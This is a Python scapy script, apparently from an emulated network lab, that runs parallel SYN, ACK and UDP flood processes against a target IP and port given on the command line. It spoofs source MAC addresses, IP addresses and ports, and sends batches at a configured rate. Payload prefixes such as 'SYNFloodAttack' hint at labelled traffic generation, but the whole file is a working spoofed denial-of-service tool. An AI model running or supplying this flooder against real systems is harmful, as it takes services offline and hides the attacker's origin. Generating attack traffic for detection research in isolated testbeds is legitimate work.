#!/usr/bin/env python3
import math
import os
import random
import sys
import time
from multiprocessing import Process

from scapy.all import *
from scapy.layers.inet import *

TARGET_MAC = "00:00:00:00:00:05"
BATCH_SIZE = 100
ATTACK_PROFILES = {
    "syn": {
        "proto": TCP,
        "flags": "S",
        "base_header_size": 54,
        "prefix": "SYNFloodAttack",
    },
    "ack": {
        "proto": TCP,
        "flags": "A",
        "base_header_size": 54,
        "prefix": "ACKFloodAttack",
    },
    "udp": {
        "proto": UDP,
        "flags": None,
        "base_header_size": 42,
        "prefix": "UDPFloodAttack",
    },
    "icmp": {
        "proto": ICMP,
        "flags": None,
        "base_header_size": 42,
        "prefix": "ICMPFloodAttack",
    },
}
ACTIVE_ATTACK_TYPES = ['syn', 'ack', 'udp']


def generate_batch_sources(batch_size):
    return [
        (f"10.0.0.{random.randint(10, 254)}", random.randint(1024, 49151))
        for _ in range(batch_size)
    ]


def _build_transport_layer(profile, source_port, dst_port):
    if profile["proto"] == TCP:
        return TCP(sport=source_port, dport=dst_port, flags=profile["flags"])
    if profile["proto"] == UDP:
        return UDP(sport=source_port, dport=54)
    return ICMP()


def construct_l2_batch(attack_type, dst_mac, dst_ip, dst_port, min_size, max_size, batch_size):
    profile = ATTACK_PROFILES[attack_type]
    src_macs = [RandMAC() for _ in range(batch_size)]
    src_ips = generate_batch_sources(batch_size)
    base_size = profile["base_header_size"]
    batch = []

    for index in range(batch_size):
        avg_payload = max(0, random.randint(min_size, max_size) - base_size)
        payload = profile["prefix"].encode() + os.urandom(max(0, avg_payload - len(profile["prefix"])))
        ether = Ether(src=src_macs[index], dst=dst_mac)
        ip = IP(src=src_ips[index][0], dst=dst_ip, ttl=random.randint(30, 128))
        transport = _build_transport_layer(profile, src_ips[index][1], dst_port)
        batch.append(ether / ip / transport / Raw(load=payload))

    return batch


def attack_process(attack_type, dst_mac, dst_ip, dst_port, duration, rate, min_size, max_size, iface):
    total_packets = int(duration * rate)
    num_batches = math.ceil(total_packets / BATCH_SIZE)
    packets_per_batch = min(BATCH_SIZE, total_packets)

    sent_packets = 0
    start_time = time.time()

    while sent_packets < total_packets:
        remaining = total_packets - sent_packets
        current_batch_size = BATCH_SIZE if remaining >= BATCH_SIZE else remaining
        batch = construct_l2_batch(
            attack_type,
            dst_mac,
            dst_ip,
            dst_port,
            min_size,
            max_size,
            current_batch_size,
        )

        sendpfast(batch, pps=rate, iface=iface, file_cache=True)
        sent_packets += current_batch_size

        elapsed = time.time() - start_time
        expected_elapsed = sent_packets / rate
        if expected_elapsed > elapsed:
            time.sleep(expected_elapsed - elapsed)


def main():
    if len(sys.argv) != 8:
        sys.exit(1)

    dst_ip = sys.argv[1]
    dst_port = int(sys.argv[2])
    duration = float(sys.argv[3])
    rate = float(sys.argv[4])
    min_size = int(sys.argv[5])
    max_size = int(sys.argv[6])
    iface = sys.argv[7]

    processes = []
    for attack_type in ACTIVE_ATTACK_TYPES:
        process = Process(
            target=attack_process,
            args=(attack_type, TARGET_MAC, dst_ip, dst_port, duration, rate, min_size, max_size, iface),
        )
        processes.append(process)
        process.start()

    for process in processes:
        process.join()


if __name__ == "__main__":
    main()
